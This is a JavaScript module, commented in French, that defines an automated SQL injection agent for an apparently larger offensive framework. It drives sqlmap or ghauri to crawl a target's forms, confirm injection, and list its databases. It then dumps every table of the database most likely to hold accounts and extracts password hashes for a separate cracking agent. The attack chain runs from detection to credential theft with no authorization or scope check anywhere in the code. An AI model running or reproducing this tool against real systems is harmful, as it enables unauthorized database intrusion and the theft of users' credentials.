/**
 * OMNI SQLi Agent V2 — détection & dump via injection SQL
 *
 * Senior :
 *   1. Cibler d'abord le formulaire / point d'entrée le plus probable (params GET+POST)
 *   2. sqlmap : crawl léger + forms, niveau 2 risque 2 (le standard senior)
 *   3. Dès qu'une injection est confirmée → identifier DBMS → lister bases → dump
 *   4. Récupère les hashs pour alimenter le cracker-agent
 *   5. Fallback ghauri si sqlmap absent
 */
'use strict';

const { AgentBase } = require('./base');

class SQLiAgent extends AgentBase {
  constructor(opts = {}) { super({ name: 'sqli', ...opts }); }
  setConfig(cfg = {}) { this.maxRisk = cfg.maxRisk || 2; this.timeout = cfg.timeout || 240000; return this; }

  async execute(target, ctx = {}) {
    const sqlmap = this.tool('sqlmap') || this.tool('ghauri');
    if (!sqlmap) {
      this.addFinding({ severity: 'info', category: 'tool', title: 'sqlmap/ghauri non installé — injection SQL non testée' });
      return { findings: this.findings, logs: this.logLines };
    }
    const { profile = {}, webBase, webApps } = ctx;
    const apps = (webApps && webApps.length) ? webApps : (webBase ? [{ url: webBase }] : []);
    const base = apps[0]?.url || `${/^https/.test(target) ? 'https' : 'http'}://${profile.ip || this._normalize(target)}`;
    const engine = /ghauri/.test(sqlmap) ? 'ghauri' : 'sqlmap';

    // 1. Détection SQLi (crawl + forms, niveau 2, risque 2 — le réglage senior)
    this.log(`💉 ${engine} : détection d'injections (crawl + forms, level 2)…`, 'step');
    const flag = engine === 'sqlmap' ? '--batch --level=2 --risk=' + this.maxRisk : '--batch --level 2 --risk ' + this.maxRisk;
    const detect = await this.run(
      engine === 'sqlmap'
        ? `sqlmap -u "${base.replace(/\/$/, '')}/" --crawl=2 --forms ${flag} --threads=4 --random-agent --smart --output-dir=${this.outputDir}/sqlmap --flush-session 2>&1 | grep -iE "parameter '.*' is vulnerable|is vulnerable|injectable|back-end DBMS|Type:" | head -30`
        : `ghauri -u "${base.replace(/\/$/, '')}/" --crawl 2 --forms ${flag} --threads 4 --random-agent --smart 2>&1 | grep -iE "vulnerable|injectable|DBMS|parameter" | head -30`,
      { timeout: 480000 });

    const dOut = detect.stdout + detect.stderr;
    const parameterMatch = dOut.match(/parameter '([^']+)' is vulnerable/i);
    const dbmsMatch = dOut.match(/(?:back-end DBMS:|DBMS:)\s*(.+)/i);
    const vuln = /is vulnerable|parameter.*vulnerable|injectable/i.test(dOut);

    if (!vuln) {
      this.addFinding({ severity: 'info', category: 'sqli-detect', title: `Aucune injection SQL évidente sur ${base}`, evidence: dOut.slice(0, 800) });
      return { findings: this.findings, logs: this.logLines, vulnerable: false };
    }

    const detail = { parameter: parameterMatch?.[1] || 'unknown', dbms: dbmsMatch?.[1]?.trim() || 'unknown', url: base + '/' };
    this.addFinding({
      severity: 'critical', category: 'sqli-vulnerable', title: `SQL Injection : paramètre '${detail.parameter}' vulnérable`, detail: `DBMS: ${detail.dbms}`, target: base, evidence: dOut.slice(0, 2500), data: detail,
    });
    this.log('🗄️  Exploitation : dump des bases non-système…', 'step');

    // 2. Listing des bases
    const dumpFlag = engine === 'sqlmap' ? `--batch --random-agent --threads=4 --time-sec=3 --level=2 --risk=${this.maxRisk}` : '--batch --random-agent --threads 4 --time-sec 3 --level 2 --risk ' + this.maxRisk;
    const dump = await this.run(
      engine === 'sqlmap'
        ? `sqlmap -u "${base.replace(/\/$/, '')}/" ${dumpFlag} --dbs --output-dir=${this.outputDir}/sqlmap 2>&1 | grep -iE "available databases|\[\*\] [a-z_]" | head -35`
        : `ghauri -u "${base.replace(/\/$/, '')}/" ${dumpFlag} --dbs 2>&1 | grep -iE "Database:|\[\*\] [a-z_]" | head -35`,
      { timeout: this.timeout });

    const dbList = (dump.stdout + dump.stderr).split('\n')
      .map(l => l.match(/(?:\[\*\]|Database:)\s+(.+)/)?.[1]?.trim())
      .filter(Boolean)
      .filter(db => !/^(information_schema|performance_schema|mysql|sys|pg_catalog|template|admin|local|config)/i.test(db));

    if (dbList.length) {
      this.addFinding({
        severity: 'high', category: 'sqli-dbs', title: `${dbList.length} base(s) de données accessible(s) par injection`, detail: dbList.join(', '), target: base,
        evidence: (dump.stdout + dump.stderr).slice(0, 1500), data: { databases: dbList },
      });

      // 3. Extraction d'identifiants / hashs depuis la base la plus prometteuse
      const targetDb = dbList.find(d => /user|admin|auth|account/.test(d)) || dbList[0];
      this.log(`🔑 Extraction identifiants de '${targetDb}'…`, 'step');
      const creds = await this.run(
        engine === 'sqlmap'
          ? `sqlmap -u "${base.replace(/\/$/, '')}/" ${dumpFlag} -D "${targetDb}" --dump-all --stop=150 --output-dir=${this.outputDir}/sqlmap 2>&1 | grep -iE "password|passwd|credential|hash|user" | tail -50`
          : `ghauri -u "${base.replace(/\/$/, '')}/" ${dumpFlag} -D "${targetDb}" --dump-all --stop 150 2>&1 | grep -iE "password|passwd|credential|hash|user" | tail -50`,
        { timeout: this.timeout });
      // Collecte de hashs probables pour le cracker-agent
      const hashRe = /\b([a-fA-F0-9]{32,128}|\$2[aby]\$\S+|\$6\$\S+)\b/g;
      const hashes = [...new Set((creds.stdout + creds.stderr).match(hashRe) || [])].slice(0, 50);
      this.addFinding({
        severity: 'critical', category: 'sqli-credentials', title: `Dump d'identifiants depuis '${targetDb}' (SQLi)`, target: base,
        evidence: creds.stdout.slice(-4000) + creds.stderr.slice(-2000),
        data: { database: targetDb, hashes: hashes.length ? hashes : undefined },
      });
    }

    return { findings: this.findings, logs: this.logLines, vulnerable: true, dbms: detail.dbms, databases: dbList };
  }

  _normalize(t) { let s = String(t).trim(); s = s.replace(/^https?:\/\//, ''); return s.split('/')[0]; }
}

module.exports = SQLiAgent;